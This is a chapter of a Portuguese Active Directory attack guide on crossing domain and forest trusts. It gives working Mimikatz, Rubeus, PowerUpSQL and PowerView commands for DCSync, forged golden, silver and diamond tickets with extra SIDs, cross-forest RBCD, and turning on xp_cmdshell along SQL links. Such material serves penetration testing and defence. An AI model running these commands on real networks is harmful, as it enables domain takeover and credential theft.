# 17. Atravessando fronteiras

O capítulo [9](../como-o-ad-funciona/trusts.md) explicou como os trusts funcionam. Este mostra o que um atacante faz com isso, partindo de um domínio que ele já controla.

## O primeiro passo: obter a chave de travessia

Controlar um domínio dá acesso às chaves que ele compartilha com os vizinhos. Há três formas de obter a **trust key**:

| Forma | Como | Observação |
|---|---|---|
| **Replicar o objeto de trust** | DCSync apontando para o GUID do objeto `trustedDomain` | Remoto; não toca no DC |
| **Replicar a conta de trust** | DCSync da conta `OUTRODOMINIO$` | A senha dela é a senha do trust: o hash NT da conta **é** a trust key RC4 |
| **Ler no próprio DC** | Extrair os segredos de trust da memória do DC | Mostra a chave de entrada e a de saída |

A chave é trocada automaticamente a cada 30 dias. Um ticket forjado que parou de funcionar costuma significar que a chave mudou.

### Na prática: obter a trust key

As três formas da tabela, na mesma ordem. O `Get-ADObject` é do módulo ActiveDirectory, da Microsoft. O **Mimikatz** é a ferramenta clássica de extração de credenciais. O **DSInternals** é um módulo PowerShell que faz DCSync com o cmdlet `Get-ADReplAccount` (capítulo [15](extracao-de-credenciais.md)). Todas exigem uma sessão com privilégio de administrador do domínio.

```powershell
# 1. replicar o objeto de trust: achar o GUID dele e pedir por GUID
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' | select name,objectguid
mimikatz.exe "lsadump::dcsync /guid:{<GUID do objeto de trust>}" "exit"
# 2. replicar a conta de trust
Get-ADReplAccount -SamAccountName parceiro$ -Server dc-br01
# 3. ler no próprio DC, em uma sessão aberta nele
mimikatz.exe "lsadump::trust /patch" "exit"
```

Para um domínio que não é o da sua sessão, acrescente `-Server <domínio>` ao `Get-ADObject` e `/domain:<domínio> /dc:<DC>` ao DCSync. Das chaves devolvidas, use a AES256. As duas primeiras formas são pedidos de replicação, com o rastro descrito no capítulo [15](extracao-de-credenciais.md); a terceira executa a ferramenta dentro de um Domain Controller, que é onde há mais vigilância.

## Do domínio filho à raiz da floresta

Dentro da floresta, os SIDs extras não são filtrados (capítulo [9](../como-o-ad-funciona/trusts.md)). A técnica consiste em produzir um ticket que carregue, nos SIDs extras, o SID do grupo **Enterprise Admins** da raiz (`<SID da raiz>-519`).

{% code title="O PAC do ticket forjado" %}
```
Usuário        : Administrator                              RID 500
Domínio        : br.acme.local                              ← o domínio FILHO, que você controla
Grupos         : 513 (Domain Users)
SIDs extras    : S-1-5-21-<SID de acme.local>-519            ← Enterprise Admins da RAIZ
```
{% endcode %}

Há duas maneiras de produzir esse ticket, que diferem em **qual** ticket do fluxo é forjado:

<figure><img src="../../.gitbook/assets/ad-fig-85.svg" alt="Os dois pontos do fluxo em que o ticket pode ser forjado"><figcaption><p>Os dois pontos do fluxo em que o ticket pode ser forjado</p></figcaption></figure>

| | Variante A: chave do krbtgt | Variante B: trust key |
|---|---|---|
| O que se forja | Um TGT do domínio filho (Golden Ticket) | O ticket de referência para a raiz |
| Depois disso | O próprio Windows pede a referência e segue | Você leva a referência ao DC da raiz e pede o service ticket |
| Passos manuais | Um | Dois |
| O que precisa | Chave do `krbtgt` do filho | Trust key |

O resultado é o mesmo: acesso à raiz como Enterprise Admin.

### Na prática: forjar o ticket com o SID extra

Tudo com o **Rubeus**, o binário .NET de Kerberos do capítulo [5](../como-o-ad-funciona/kerberos.md). O verbo `golden` fabrica um TGT. O verbo `silver` fabrica um ticket para o serviço indicado em `/service`; quando esse serviço é `krbtgt/<domínio de destino>`, o que sai é uma referência. A opção `/ldap` busca no diretório os dados reais do usuário para preencher o PAC, e `/sids` acrescenta os SIDs extras.

```powershell
# o SID do domínio raiz, para montar <SID da raiz>-519
Get-ADDomain -Identity acme.local | select DomainSID

# VARIANTE A: um TGT do filho com o SID extra, já injetado na sessão
Rubeus.exe golden /user:Administrator /id:500 /domain:br.acme.local /sid:<SID de br.acme.local> /groups:513 /sids:<SID de acme.local>-519 /aes256:<chave aes256 do krbtgt de br.acme.local> /ptt

# VARIANTE B: 1. forjar a referência com a trust key
Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/ACME.LOCAL /aes256:<trust key aes256> /sids:<SID de acme.local>-519 /nowrap
# 2. trocá-la por um service ticket no DC da raiz
Rubeus.exe asktgs /service:HOST/dc01.acme.local /dc:dc01.acme.local /ticket:<base64 da referência> /ptt

# conferir o ticket e usar
klist
winrs -r:dc01.acme.local cmd
```

Na variante A, o ticket injetado é um TGT: ao acessar qualquer serviço da raiz, o Windows pede a referência e o service ticket sozinho. Na variante B, você recebe só o service ticket que pediu, e repete o `asktgs` para cada serviço.

{% hint style="success" %}
**Em uma frase**

Dentro da floresta, administrar um domínio é administrar todos. Não é uma falha; é o motivo de a fronteira de segurança ser a floresta.
{% endhint %}

## A versão que não chama atenção

Um ticket de "Administrator do filho com SID de Enterprise Admins" é exatamente o que os sensores nos DCs procuram. A versão discreta troca a **identidade** que o ticket apresenta:

{% code title="Disfarçando o ticket como tráfego entre Domain Controllers" %}
```
Em vez de:      usuário     = Administrator
                SIDs extras = <raiz>-519         (Enterprise Admins)

Usa-se:         usuário     = DC-BR01$           (a conta de máquina de um DC do filho)
                SIDs extras = <raiz>-516         (Domain Controllers da raiz)
                              S-1-5-9            (Enterprise Domain Controllers)

Um DC falando com outro DC, apresentando esses grupos, é o que acontece na replicação normal.
E esses grupos têm o direito de replicar o diretório.
```
{% endcode %}

Combinada com a alteração de um TGT real em vez da fabricação de um novo (Diamond Ticket, capítulo [18](persistencia-e-dominancia.md)), é a forma com menor chance de alerta.

### Na prática: o mesmo ticket com identidade de Domain Controller

Os mesmos verbos do Rubeus, trocando a identidade e os SIDs extras. O verbo `diamond` pede antes um TGT real com a conta e a senha informadas em `/user` e `/password`, e só então reescreve o PAC com a chave do `krbtgt` (`/krbkey`).

```powershell
# Golden Ticket em nome da conta de máquina do DC do filho
Rubeus.exe golden /user:dc-br01$ /id:<RID de dc-br01$> /domain:br.acme.local /sid:<SID de br.acme.local> /groups:513 /sids:<SID de acme.local>-516,S-1-5-9 /aes256:<chave aes256 do krbtgt> /dc:dc-br01.br.acme.local /ptt
# ou Diamond Ticket: parte do TGT real de uma conta comum
Rubeus.exe diamond /krbkey:<chave aes256 do krbtgt> /user:ana /password:<senha da ana> /enctype:aes /ticketuser:dc-br01$ /domain:br.acme.local /dc:dc-br01.br.acme.local /ticketuserid:<RID de dc-br01$> /sids:<SID de acme.local>-516,S-1-5-9 /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
# com esses grupos, o que se faz na raiz é replicar
mimikatz.exe "lsadump::dcsync /user:acme\krbtgt /domain:acme.local" "exit"
```

O `/createnetonly ... /show /ptt` abre um processo novo com identidade de rede e injeta o ticket nele (capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md)); exige prompt elevado. O DCSync é feito de dentro desse processo.

## Outros caminhos dentro da floresta

A travessia por ticket é a que sempre funciona, mas não é a única. Dois recursos da floresta inteira também levam à raiz, e às vezes com menos ruído:

- **A PKI.** Templates e CAs são da floresta (capítulo [8](../como-o-ad-funciona/certificados.md)). Um template vulnerável permite pedir um certificado como um administrador da raiz, a partir de qualquer domínio.
- **A conta de sincronização com a nuvem.** Ela pertence ao domínio raiz e replica o diretório (capítulo [10](../como-o-ad-funciona/identidade-hibrida.md)). Quem a obtém em um servidor do domínio filho chega à raiz.

## Entre florestas: atravessar como você mesmo

Entre florestas, os SIDs privilegiados são removidos. Com a trust key, você ainda consegue fabricar a referência, mas **o que chega do outro lado são só as suas identidades reais**.

<figure><img src="../../.gitbook/assets/ad-fig-86.svg" alt="A mesma tentativa da seção anterior, agora ENTRE florestas"><figcaption><p>A mesma tentativa da seção anterior, agora ENTRE florestas</p></figcaption></figure>

Isso ainda é útil: você acessa tudo o que alguém, do outro lado, **concedeu explicitamente** a contas ou grupos da sua floresta. Compartilhamentos liberados para "os administradores do parceiro" são o exemplo típico.

### Na prática: atravessar com a referência forjada

O mesmo `silver` do Rubeus, agora com a chave do trust entre as florestas e **sem** `/sids`, que seria filtrado. Rode em uma sessão do domínio de origem, para que o `/ldap` encontre os dados do usuário.

```powershell
# 1. a referência para a outra floresta, com a sua identidade real
Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/PARCEIRO.LOCAL /aes256:<trust key aes256> /sid:<SID de br.acme.local> /nowrap
# 2. trocá-la por um service ticket no DC de lá
Rubeus.exe asktgs /service:CIFS/dc-p01.parceiro.local /dc:dc-p01.parceiro.local /ticket:<base64 da referência> /ptt
# 3. ver o que foi compartilhado com essa identidade
net view \\dc-p01.parceiro.local\
dir \\dc-p01.parceiro.local\<compartilhamento>
```

Não há como listar de fora onde a sua identidade tem acesso. Pede-se um service ticket para cada serviço de interesse e tenta-se o acesso.

## Entre florestas: reivindicando um grupo de lá

Se o trust tem **SID History habilitado**, os SIDs com RID ≥ 1000 passam. A técnica:

1. Confirmar nas propriedades do trust que o SID History está habilitado.
2. Listar, na outra floresta, os grupos com **RID ≥ 1000** (os criados pela organização).
3. Forjar a referência com o SID de um desses grupos nos SIDs extras.
4. Usar o ticket.

{% code title="Procurando grupos reivindicáveis na outra floresta" %}
```
SID de parceiro.local = S-1-5-21-4444444444-5555555555-6666666666

Grupos com RID ≥ 1000:
    AdminsDoProjeto     ...-1106      ← candidato: nome sugere privilégio
    Auditores           ...-1107
    ImpressorasRH       ...-1112

Não servem (RID < 1000, sempre filtrados):
    Domain Admins       ...-512
    Administrators      S-1-5-32-544
```
{% endcode %}

{% hint style="warning" %}
**Erro comum**

"Vou enumerar onde esse grupo tem acesso antes de usar." Na maior parte das vezes não há como descobrir isso de fora. O que se faz é escolher o grupo mais promissor pelo nome e pela descrição, e **tentar**.
{% endhint %}

### Na prática: reivindicar um grupo com RID a partir de 1000

O módulo ActiveDirectory lista os grupos candidatos, filtrando pelo SID. O Rubeus forja a mesma referência da seção anterior, agora com o SID do grupo escolhido em `/sids`. Conferir se o trust aceita SID History é enumeração, e está no capítulo [9](../como-o-ad-funciona/trusts.md).

```powershell
# 1. os grupos de lá com RID a partir de 1000
Get-ADGroup -Filter 'SID -ge "<SID de parceiro.local>-1000"' -Server parceiro.local
# 2. a referência, com o SID do grupo escolhido
Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/PARCEIRO.LOCAL /aes256:<trust key aes256> /sids:<SID de parceiro.local>-1106 /nowrap
# 3. tentar um serviço em que o grupo possa ter acesso
Rubeus.exe asktgs /service:host/<servidor>.parceiro.local /dc:dc-p01.parceiro.local /ticket:<base64 da referência> /ptt
winrs -r:<servidor>.parceiro.local cmd
# 4. dentro da sessão: o grupo reivindicado aparece na lista
whoami /groups
```

## A conta de trust como ponto de apoio

A conta de trust (`OUTRODOMINIO$`) é uma conta comum cuja chave você obtém por replicação. Autenticando-se como ela, você é visto pela outra floresta como um **usuário autenticado qualquer**. Isso parece pouco, mas é o suficiente para usar o que qualquer usuário pode fazer lá, incluindo **criar contas de computador** (a cota padrão é 10).

<figure><img src="../../.gitbook/assets/ad-fig-87.svg" alt="RBCD atravessando uma floresta. A conta de trust fornece o ingrediente que faltava"><figcaption><p>RBCD atravessando uma floresta. A conta de trust fornece o ingrediente que faltava</p></figcaption></figure>

Os dois ingredientes da RBCD (capítulo [6](../como-o-ad-funciona/delegacao-kerberos.md)) continuam os mesmos: escrita sobre o alvo e uma conta com SPN. A diferença é que a conta com SPN precisa existir **na floresta do alvo**, e a conta de trust é o meio de criá-la.

### Na prática: RBCD em outra floresta, com a conta de trust

A cadeia é a do capítulo [6](../como-o-ad-funciona/delegacao-kerberos.md), com dois acréscimos: de onde vem a identidade que cria a conta de computador, e as opções que apontam cada comando para a floresta de lá (`-Domain`, `-Server`, `/domain`, `/dc`). O **Powermad** é um script PowerShell que cria contas de computador usando a cota de qualquer usuário autenticado.

```powershell
# 1. a chave da conta de trust, por replicação, e um TGT como ela
Get-ADReplAccount -SamAccountName parceiro$ -Server dc-br01
Rubeus.exe asktgt /user:parceiro$ /aes256:<chave aes256 da conta de trust> /opsec /outfile:trust.tgt
Rubeus.exe ptt /ticket:trust.tgt
# 2. com esse ticket na sessão: criar a conta de computador na floresta de lá
New-MachineAccount -Domain parceiro.local -MachineAccount pc-novo -Password $(ConvertTo-SecureString '<senha>' -AsPlainText -Force) -Verbose
# 3. em uma sessão da conta que tem escrita sobre o alvo: configurar a RBCD
Set-ADComputer -Identity <servidor alvo> -Server parceiro.local -PrincipalsAllowedToDelegateToAccount pc-novo$ -Verbose
# 4. a chave da conta criada, um TGT dela e o S4U, tudo apontado para lá
Rubeus.exe hash /user:pc-novo$ /password:<senha> /domain:parceiro.local
Rubeus.exe asktgt /user:pc-novo$ /aes256:<chave calculada> /domain:parceiro.local /opsec /force /outfile:pc-novo.kirbi
Rubeus.exe s4u /user:pc-novo$ /domain:parceiro.local /msdsspn:cifs/<servidor alvo>.parceiro.local /impersonateuser:administrator /altservice:http,host,cifs /dc:dc-p01.parceiro.local /ptt /ticket:pc-novo.kirbi
```

O `/altservice` troca a classe de serviço do ticket final, e um só pedido rende acesso a arquivos, WinRM e serviços do servidor alvo.

## Bancos de dados ligados

Servidores de banco de dados mapeiam usuários do domínio para papéis do banco, então fazem parte das relações de confiança do ambiente. E têm um recurso próprio de confiança: o **link** entre servidores.

Um link permite que um servidor execute consultas em outro. O ponto crítico é que o link é configurado com **uma identidade fixa** no destino.

<figure><img src="../../.gitbook/assets/ad-fig-88.svg" alt="Uma cadeia de links. O privilégio muda a cada salto, conforme a identidade configurada no link"><figcaption><p>Uma cadeia de links. O privilégio muda a cada salto, conforme a identidade configurada no link</p></figcaption></figure>

Três propriedades tornam isso um caminho de ataque:

- **Basta o acesso mínimo** (`public`) no primeiro servidor para enumerar e usar os links.
- **Os links se encadeiam.** De A você consulta B, e por B consulta C.
- **Links atravessam florestas** sem depender dos trusts do AD.

{% code title="Consultas através de links, da mais simples à aninhada" %}
```
-- o que há ligado a este servidor?
select * from master..sysservers

-- executar uma consulta no servidor ligado
select * from openquery("SQL-B", 'select @@version')

-- atravessar dois links: repare nas aspas dobradas a cada nível
select * from openquery("SQL-B", 'select * from openquery("SQL-C", ''select @@version'')')
```
{% endcode %}

De consulta a execução de comandos:

| Peça | O que é |
|---|---|
| `xp_cmdshell` | Procedimento que executa um comando do sistema operacional, com a conta do serviço de banco |
| `rpc out` | Opção do link que permite executar procedimentos no servidor remoto. Vem desligada |
| `EXECUTE(...) AT servidor` | Forma de executar um comando no servidor ligado, quando `rpc out` está ligado |

Se você chega ao último servidor como administrador do banco, pode ligar o `xp_cmdshell` lá e executar comandos. O que você obtém é um processo rodando como **a conta do serviço de banco de dados** daquele servidor: um ponto de apoio em outra floresta.

### Na prática: mapear instâncias e links

O **PowerUpSQL** é um módulo PowerShell de auditoria e ataque a SQL Server. Ele descobre as instâncias pelos SPNs registrados no diretório, sem varrer a rede, testa em quais a sua conta consegue entrar e segue os links sozinho. As consultas manuais do quadro acima rodam em qualquer cliente SQL (o HeidiSQL, por exemplo), conectado com a autenticação do Windows.

```powershell
Import-Module <pasta>\PowerUpSQL.psd1
# as instâncias do domínio, e em quais a sua conta entra
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -Verbose
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose
# os links de uma instância, e depois a cadeia inteira a partir dela
Get-SQLServerLink -Instance sql-a.br.acme.local -Verbose
Get-SQLServerLinkCrawl -Instance sql-a -Verbose
```

Na saída do último comando, olhe em cada nó com que identidade você chega e se ela é administradora do banco.

### Na prática: executar comandos ao longo da cadeia

O mesmo comando de varredura aceita uma consulta para rodar nos nós. Ligar o `rpc out` e o `xp_cmdshell` é feito com SQL, **no servidor que é dono do link** (SQL-B, na figura) e com direito de administrador do banco nele. Na prática, isso costuma ser feito de um shell já obtido naquele servidor, com `Invoke-SqlCmd -Query "..."`.

```powershell
# tentar em todos os nós: responde onde o xp_cmdshell já está ligado
Get-SQLServerLinkCrawl -Instance sql-a -Query 'exec master..xp_cmdshell ''whoami'''
# em SQL-B, cujo link para SQL-C usa "sa": liberar a execução remota e ligar o xp_cmdshell no destino
exec sp_serveroption @server='SQL-C', @optname='rpc', @optvalue='TRUE'
exec sp_serveroption @server='SQL-C', @optname='rpc out', @optvalue='TRUE'
EXECUTE ('sp_configure ''show advanced options'',1;reconfigure;') AT "SQL-C"
EXECUTE ('sp_configure ''xp_cmdshell'',1;reconfigure') AT "SQL-C"
# executar em um nó só
Get-SQLServerLinkCrawl -Instance sql-a -Query 'exec master..xp_cmdshell ''<comando>''' -QueryTarget sql-c
```

Sem `-QueryTarget`, o comando roda em todos os nós onde for possível. O `<comando>` costuma ser um PowerShell que carrega algo em memória; os cuidados para isso estão no capítulo [12](../as-defesas/operando-sob-defesa.md).

{% hint style="warning" %}
**Rastro**

Um processo de linha de comando ou de PowerShell criado pelo serviço de banco de dados, baixando conteúdo da rede, é uma das detecções mais antigas e confiáveis de qualquer EDR.
{% endhint %}

## Membros externos e permissões cruzadas

Com um ponto de apoio em outra floresta, a enumeração recomeça (capítulo [13](ciclo-de-ataque-e-enumeracao.md)), agora com duas perguntas próprias de fronteira:

<figure><img src="../../.gitbook/assets/ad-fig-89.svg" alt="Dois mecanismos combinados. A permissão direta leva à conta; o grupo leva ao domínio"><figcaption><p>Dois mecanismos combinados. A permissão direta leva à conta; o grupo leva ao domínio</p></figcaption></figure>

- **Que contas de fora estão em grupos daqui?** (FSPs)
- **Que permissões minhas existem sobre objetos de lá?** (ACLs com o seu SID)

A figura mostra como as duas se combinam: uma conta da floresta A controla uma conta da floresta B, que por sua vez é administradora na floresta A. O caminho sai de uma floresta, passa pela outra e volta com mais privilégio.

### Na prática: da permissão cruzada ao grupo de lá

Tudo com o **PowerView**, o script PowerShell de enumeração, apontado para o outro domínio com `-Domain`. As duas consultas de enumeração aparecem aqui só para situar a cadeia; elas são explicadas nos capítulos [9](../como-o-ad-funciona/trusts.md) e [16](de-uma-permissao-a-um-acesso.md).

```powershell
# 1. permissões interessantes sobre objetos da outra floresta
Find-InterestingDomainAcl -ResolveGUIDs -Domain parceiro.local
# 2. usar a permissão sobre a conta X: aqui, redefinindo a senha dela
Set-DomainUserPassword -Identity integracao -AccountPassword (ConvertTo-SecureString '<senha nova>' -AsPlainText -Force) -Domain parceiro.local -Verbose
# 3. contas de fora em grupos do domínio atual, e de quem é o SID listado
Find-ForeignGroup -Verbose
Get-DomainUser -Domain parceiro.local | ?{$_.ObjectSid -eq '<SID listado>'}
# 4. usar a conta X, que é membro externo de um grupo administrativo daqui
winrs -r:<DC do domínio atual> -u:parceiro\integracao -p:<senha nova> "whoami"
```

Redefinir a senha é a forma mais simples e a menos discreta (capítulo [16](de-uma-permissao-a-um-acesso.md)). O último passo também pode ser feito por PowerShell Remoting, com um objeto de credencial (capítulo [14](acesso-a-maquinas.md)).

## Florestas administrativas

O modelo de floresta bastion (capítulo [9](../como-o-ad-funciona/trusts.md)) concentra a administração em uma floresta separada. A cadeia de ataque é curta, mas tem um obstáculo prático que vale entender:

| Passo | O que acontece |
|---|---|
| 1 | Encontrar uma conta sua que seja membro externo de um grupo privilegiado **na bastion** |
| 2 | Com esse acesso, replicar as credenciais do administrador da bastion |
| 3 | Verificar os **Shadow Principals**: quem é membro, e que grupo de produção cada um representa |
| 4 | Acessar a produção como esse membro |

O obstáculo: a floresta de produção costuma não ter relação nenhuma com o seu domínio de origem. **Não há nome resolvível nem caminho Kerberos**. Só resta acessá-la **por endereço IP**, o que derruba a autenticação para NTLM (capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md)), e o NTLM não aceita chave AES nem ticket: precisa da **senha** ou do hash NT.

É uma boa ilustração de por que conhecer os dois protocolos importa. Ter a chave AES de uma conta e não conseguir usá-la, por falta de caminho Kerberos, é uma situação real.

### Na prática: da floresta administrativa à produção

As consultas dos passos 1 e 3 da tabela (membros externos e Shadow Principals) são enumeração, e estão no capítulo [9](../como-o-ad-funciona/trusts.md). Aqui ficam os passos de abuso. O DCSync usa o DSInternals. A senha em texto claro, que o NTLM exige, tem uma fonte comum: uma tarefa agendada no DC de lá, lida com o **SharpDPAPI** (capítulo [15](extracao-de-credenciais.md)). O restante são comandos do próprio Windows.

```powershell
# passo 2: replicar o administrador da floresta administrativa
Get-ADReplAccount -SamAccountName Administrator -Server <DC da floresta administrativa>
# em uma sessão no DC de lá: senhas guardadas pela máquina, e o endereço do DC da produção
SharpDPAPI.exe machinecredentials
Get-DnsServerZone -ZoneName <domínio de produção> | fl *
# passo 4, da sua máquina: aceitar conexão por IP (PowerShell elevado)
Set-Item WSMan:\localhost\Client\TrustedHosts * -Force
# criar um processo com a identidade de rede do administrador de lá; o runas pede a senha
runas /user:<floresta administrativa>\administrator /netonly powershell
# no processo novo: conectar por IP, usando NTLM com a credencial implícita
Enter-PSSession <IP do DC da produção> -Authentication NegotiateWithImplicitCredential
```

O `TrustedHosts` existe porque, sem Kerberos, o cliente não tem como confirmar a identidade do servidor: ele só conecta por NTLM a destinos que você declarou aceitáveis. O valor `*` aceita qualquer destino; desfaça ao terminar.

## Trust externo não transitivo

Controlando um domínio que tem um trust externo com um domínio filho de outra floresta, você alcança a floresta inteira dele, pelo mecanismo do capítulo [9](../como-o-ad-funciona/trusts.md):

<figure><img src="../../.gitbook/assets/ad-fig-90.svg" alt="De um trust externo com um domínio filho até a raiz da floresta dele"><figcaption><p>De um trust externo com um domínio filho até a raiz da floresta dele</p></figcaption></figure>

O que se ganha é **alcance**, não privilégio: você passa a poder enumerar e atacar a raiz como um usuário autenticado. É o início de um novo ciclo, em um domínio que deveria estar fora do seu campo.

### Na prática: a cadeia de pedidos de ticket

Quatro pedidos com o `asktgs` do Rubeus, cada um usando o ticket obtido no anterior. No exemplo, você controla `parceiro.local`, que tem um trust externo com `br.acme.local`, e o objetivo é a raiz `acme.local`. O que muda de um pedido para o outro é **a quem** se pede (`/dc`) e **o que** se pede (`/service`).

```powershell
# ponto de partida: um TGT do domínio que você controla, em base64
Rubeus.exe asktgt /user:Administrator /domain:parceiro.local /aes256:<chave aes256> /nowrap /ptt
# 1. ao seu DC: a referência para o domínio com quem há trust (uso normal)
Rubeus.exe asktgs /service:krbtgt/br.acme.local /dc:dc-p01.parceiro.local /ticket:<TGT do ponto de partida> /nowrap
# 2. ao DC de lá: um TGT "local", emitido por ele
Rubeus.exe asktgs /service:krbtgt/br.acme.local /dc:dc-br01.br.acme.local /targetdomain:br.acme.local /ticket:<referência do passo 1> /nowrap
# 3. ao mesmo DC, com o TGT local: a referência para a raiz
Rubeus.exe asktgs /service:krbtgt/acme.local /dc:dc-br01.br.acme.local /targetdomain:br.acme.local /ticket:<TGT local do passo 2> /nowrap
# 4. ao DC da raiz: o service ticket, injetado na sessão
Rubeus.exe asktgs /service:CIFS/dc01.acme.local /dc:dc01.acme.local /ticket:<referência do passo 3> /nowrap /ptt
dir \\dc01.acme.local\SYSVOL
```

O passo 2 é o que faz a diferença. O serviço pedido é o mesmo do passo 1, mas quem emite agora é o DC de `br.acme.local`: o ticket resultante é um TGT daquele domínio, e não mais uma referência vinda de fora.

## Roteiro: do que eu tenho para onde eu vou

| Você controla... | E existe... | Então... |
|---|---|---|
| Um domínio filho | (nada mais é preciso) | Raiz da floresta, por ticket com SID extra |
| Um domínio filho | PKI com template vulnerável | Raiz, por certificado |
| Um domínio | Trust entre florestas com SID History | Grupos com RID ≥ 1000 de lá |
| Um domínio | Trust entre florestas, sem SID History | Você mesmo, e o que foi compartilhado |
| Uma conta | Escrita sobre um computador de outra floresta | RBCD, com conta criada via conta de trust |
| Acesso mínimo a um banco | Links para outros servidores | Execução ao longo da cadeia |
| Uma conta | Ela é membro externo de um grupo de lá | Os direitos daquele grupo |
| Um domínio | Ele é a floresta administrativa de outro | A produção, via Shadow Principals |
| Um domínio | Trust externo com um filho de outra floresta | Acesso autenticado à floresta inteira |

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

Dentro da floresta, um SID extra basta. Entre florestas, o filtro obriga a usar o que foi compartilhado: grupos personalizados, permissões cruzadas, membros externos, bancos ligados, PKI comum e florestas administrativas.
{% endhint %}
